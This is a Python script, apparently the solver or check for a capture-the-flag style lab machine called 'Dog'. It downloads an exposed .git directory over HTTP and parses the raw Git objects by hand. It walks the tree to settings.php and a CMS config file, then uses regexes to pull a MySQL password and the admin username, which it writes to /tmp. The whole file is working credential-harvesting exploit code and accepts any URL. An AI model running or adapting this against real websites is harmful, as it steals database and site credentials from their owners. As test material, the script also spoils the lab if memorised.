"""Recover Dog's deliberately exposed historical Git configuration via HTTP.

This runs as an independent network client. It neither reads the local target
image nor uses the Docker socket. Reconstruct only Git objects required for
the old CMS configuration and the site maintenance contact.
"""
from __future__ import annotations

import argparse
import json
import os
from pathlib import Path
import re
import zlib
from urllib.parse import urljoin

import requests


def fetch(url: str) -> bytes:
    response = requests.get(url, timeout=20)
    response.raise_for_status()
    return response.content


def inspect(base: str) -> tuple[str, str]:
    base = base.rstrip("/") + "/"
    head = fetch(urljoin(base, ".git/HEAD")).decode("ascii").strip()
    if not head.startswith("ref: refs/heads/"):
        raise AssertionError("The public Git HEAD does not advertise an ordinary branch")
    commit_sha = fetch(urljoin(base, ".git/" + head[5:])).decode("ascii").strip()
    if not re.fullmatch("[0-9a-f]{40}", commit_sha):
        raise AssertionError("Unexpected Git ref format")

    def obj(sha: str) -> tuple[str, bytes]:
        raw = zlib.decompress(fetch(urljoin(base, f".git/objects/{sha[:2]}/{sha[2:]}")))
        meta, sep, data = raw.partition(b"\0")
        if sep != b"\0":
            raise AssertionError("Malformed Git object")
        kind, size = meta.decode("ascii").split(" ", 1)
        if len(data) != int(size):
            raise AssertionError("Incorrect Git object size")
        return kind, data

    kind, commit = obj(commit_sha)
    assert kind == "commit"
    tree_line = next((line for line in commit.splitlines() if line.startswith(b"tree ")), None)
    assert tree_line is not None, "Missing Git tree reference"
    root_sha = tree_line[5:].decode("ascii")

    def walk(tree_sha: str, parts: list[str]) -> bytes:
        kind, payload = obj(tree_sha)
        assert kind == "tree"
        offset = 0
        while offset < len(payload):
            marker = payload.index(b"\0", offset)
            meta = payload[offset:marker].decode("utf-8")
            mode, filename = meta.split(" ", 1)
            entry_sha = payload[marker + 1:marker + 21].hex()
            offset = marker + 21
            if filename == parts[0]:
                if len(parts) == 1:
                    kind, result = obj(entry_sha)
                    assert kind == "blob"
                    return result
                return walk(entry_sha, parts[1:])
        raise AssertionError("Required historical Git configuration was not committed: " + "/".join(parts))

    settings = walk(root_sha, ["settings.php"]).decode("utf-8")
    config = json.loads(walk(root_sha, ["files", "config_dog_blog", "active", "update.settings.json"]))
    credential = re.search(r"mysql://dog_blog:([^@\s]+)@localhost/dog_blog", settings)
    if not credential:
        raise AssertionError("Historical settings do not contain a usable site credential")
    email = config.get("email", "")
    if not isinstance(email, str) or not re.fullmatch(r"[a-zA-Z0-9._%+-]+@dog\.test", email):
        raise AssertionError("Cannot identify the CMS site account from historical metadata")
    return email.split("@", 1)[0], credential.group(1)


def main() -> None:
    p = argparse.ArgumentParser()
    p.add_argument("--url", required=True)
    p.add_argument("--output", required=True)
    args = p.parse_args()
    username, password = inspect(args.url)
    result = Path(args.output)
    if not str(result.resolve()).startswith("/tmp/"):
        raise SystemExit("Output must stay under temporary client space")
    fd = os.open(result, os.O_CREAT | os.O_WRONLY | os.O_TRUNC, 0o600)
    with os.fdopen(fd, "w", encoding="utf-8") as stream:
        stream.write(username + "\n" + password + "\n")
    print("PASS: recovered CMS account identity and site credential solely from public HTTP Git history")


if __name__ == "__main__":
    main()
